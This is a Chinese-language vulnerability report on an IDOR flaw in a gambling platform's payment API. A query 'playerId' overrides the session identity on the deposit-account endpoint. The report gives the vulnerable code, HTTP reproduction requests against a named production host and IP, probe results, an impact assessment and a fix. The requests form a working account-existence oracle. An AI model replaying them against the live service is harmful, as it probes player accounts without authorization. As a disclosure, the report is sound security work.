# NN88 nn88-prod-api GET /payment/deposits/account 被 query.playerId 覆盖会话身份（读侧 IDOR / 玩家状态 oracle）

> 关联条目：写侧同源缺陷见 `nn88-payment-playerid-massassignment-payout-deposit-withdraw`（body spread `{playerId, ...dto}`，可代改收款账户/代建充值单/代发起提现，high）。本条是**读侧**独立入口，只有 GET + query spread，影响限于 oracle 级。

## 一、原理

服务端（prod `dist/main.js`，BUILD v0.3.1-20261109-e9fc617）在入金渠道查询入口把会话身份与 query 做对象展开：

```js
// @1738026
async depositAccount(playerId, query) {
  return channelView(await depositAccountFor({ playerId, ...query }));
}
```

- `playerId` 来自 JWT 会话，放在展开对象**之前** ⇒ query 自带 `playerId` 会覆盖会话值。
- `DepositAccountQueryDto`（@1699483）只声明 `method`（`IsIn(["BANK_TRANSFER","EWALLET"])`）与 `amount`（金额正则），**未声明 playerId**。
- 全局管道 `app.useGlobalPipes(new ValidationPipe({ transform: true }))`（@1959）**未开 whitelist / forbidNonWhitelisted**，未知字段不被剥离。
- `payingPlayer()`（@1490065）按 `input.playerId` 查 player，只校验 `status === 'ACTIVE'` 与所属租户 `plan_type === 'OWN'`，**不校验目标 player 是否属于调用者**。

结论：任意玩家的 JWT 只要带 `?playerId=<他人 UUID>`，服务端就改按他人身份解析该请求。

## 二、前置

- 目标 API 可达：`Host: nn88-prod-api.<brand>.club`（实测 13.140.64.112:443）
- 自助注册玩家号：`POST /auth/register` 只要 `email`+`password`，返回 201，无邮箱验证、无验证码
- `POST /auth/login` 带 `device:{key:<32 字节 base64url>, platform:"web"}` 换 player JWT（`typ:"player"`），JWT payload 的 `id` 即 playerId
- 另需任意一个目标 player UUID（同 OWN 租户内）
- 执行机有系统代理时加 `--noproxy '*'`

## 三、复现

### 0) 自助注册 + 登录（无邮箱验证）

```http
POST /auth/register HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Content-Type: application/json

{"email":"test-a-<rand>@example.com","password":"<REDACTED>","phone":"+6012345xxxx"}
```
→ `201 Created`（响应体为空）

```http
POST /auth/login HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Content-Type: application/json

{"email":"test-a-<rand>@example.com","password":"<REDACTED>","device":{"key":"<32字节 base64url>","platform":"web"}}
```
→ `201 {"success":true,"data":{"token":"eyJ...typ":"player"...}}`

同法再建 B 号，记录两条 token 与各自 playerId。

### 1) 基线：本人身份正常返回入金渠道

```http
GET /payment/deposits/account?method=BANK_TRANSFER&amount=100.00 HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Authorization: Bearer <A token>
```
→ `200`
```json
{"success":true,"data":{"id":"112c6300-315c-44fb-97dd-25c4c05f878b","direction":"DEPOSIT","method":"BANK_TRANSFER","name":"Bank转账 ( 附Receipt )","bankName":"Maybank Islamic Berhad","accountName":"<PLATFORM_BENEFICIARY>","accountNumber":"5642******46","minAmount":"100.00","maxAmount":null,"provider":"MANUAL","schedule":null}}
```

### 2) 注入他人 playerId：仍 200，响应与基线逐字段相同

```http
GET /payment/deposits/account?method=BANK_TRANSFER&amount=100.00&playerId=<B uuid> HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Authorization: Bearer <A token>
```
→ `200`，`data.id` 仍为 `112c6300-...`，同一银行/账户/minAmount（未返回 B 的任何个人数据）。

### 3) 决定性证据：不存在的 UUID 触发 403 而非按会话返回 200

```http
GET /payment/deposits/account?method=BANK_TRANSFER&amount=100.00&playerId=00000000-0000-4000-8000-000000000000 HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Authorization: Bearer <A token>
```
→ `403 {"statusCode":403,"message":"[5006] Player is not active","error":"NOT_ALLOWED","code":5006}`

同一请求不带 `playerId` 时为 `200`。二者对照即证明**身份取自 query.playerId，而不是 JWT 会话**。

### 4) 影响边界探针

| 探针 | 结果 | 说明 |
|---|---|---|
| `&playerId=not-a-uuid` | 500 | 无堆栈/配置泄露 |
| `&playerId[]=x` / `&playerId[B]=x` | 500 | query 变数组导致 Prisma 类型错误 |
| 重复 `playerId` 两次 | 500 | 同上 |
| `method=CRYPTO/USDT/ALIPAY/...` | 400 `method must be one of BANK_TRANSFER, EWALLET` | 方法白名单有效 |
| `method=EWALLET&playerId=<B>` | 200，另一平台级通道（provider=KIRAPAY，min 100.00 / max 9999.00） | 与注入对象无关 |
| `amount=1.00&playerId=<A 或 B>` | 400 `[5002] amount must be at least 100.00` | 两侧同文案，仅暴露该玩家自定义下限 |

### 5) 阴性对照：列表端点不吃 query.playerId

```http
GET /payment/deposits?page=1&pageSize=20&playerId=<B uuid> HTTP/1.1
Host: nn88-prod-api.88niuniu.club
Authorization: Bearer <A token>
```
→ `200 {"success":true,"data":{"results":[],"meta":{"totalResults":0}}}`（B 名下实际有 2 张充值单；`/payment/withdrawals?playerId=<B>` 同为 0）

⇒ 列表端点的 `where` 恒为会话 playerId，**只有 deposit-account 一处展开发散**。

## 四、判据

1. 带 `?playerId=<存在的他人 UUID>` 返回 200；换成不存在的 UUID 返回 `403 [5006]`；去掉参数恢复 200 ⇒ 服务端按注入值取人。
2. 注入后的响应与本人自查逐字段一致（同一 channel id、同一平台入金账户、同一 minAmount）⇒ 影响不是「读他人数据」，而是身份替换后的平台级查询。
3. 列表端点加同一 `playerId` 仍 `totalResults=0` ⇒ 不要误扩成「可读他人订单」。

## 五、影响（实测上限，定 low）

- **玩家存在性 / ACTIVE 状态 oracle**：注入不存在或非 ACTIVE 的 UUID → `403 [5006] Player is not active`；存在且 ACTIVE → `200`。可当 UUID 有效性/封禁状态判定器，无频率限制。
- **他人自定义入金下限差异**：唯一按注入 player 区分的输入是 `depositMinOf(playerId)`，`5002` 文案会回显该玩家下限（新账号均为默认 100.00，未取到差异样本）。
- **拿不到的东西（已逐一验证阴性）**：不返回他人订单、余额、收款账户、手机号、邮箱；`/payment/deposits`、`/payment/withdrawals` 的 `where` 恒为会话 playerId。
- **跨租户不可达**：`payingPlayer` 强制目标租户 `plan_type === 'OWN'`，平台仅一个 OWN 租户，注入其它租户玩家一律 403 `[5006]`。

## 六、修复方向

DTO 显式声明并拒绝 `playerId`（`@IsEmpty()`），管道改 `new ValidationPipe({whitelist:true, forbidNonWhitelisted:true})`；`payingPlayer` 增加「目标 player 必须等于会话 playerId」的归属校验，而不是只看 status/plan_type。